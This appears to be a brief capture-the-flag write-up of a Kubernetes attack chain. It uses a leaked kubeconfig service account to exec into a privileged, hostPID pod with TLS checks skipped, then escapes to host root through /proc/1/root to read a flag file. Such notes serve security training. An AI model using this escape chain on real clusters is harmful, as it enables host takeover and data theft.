# k8s-11 exploitation chain
Channel: /etc/luanniao/kubeconfig (SA system:serviceaccount:default:agent-entry)
Entry: POST /api/v1/namespaces/default/pods/privileged-pod/exec (kubectl exec --insecure-skip-tls-verify)
Vuln: privileged-pod runs privileged=true, hostPID=true, container breakout at uid=0 with full caps (CapEff=000001ffffffffff incl CAP_SYS_ADMIN)
Escape: host PID namespace shared -> host root reachable at /proc/1/root
Flag: /proc/1/root/host-flag/flag.txt  (= host path /host-flag/flag.txt)
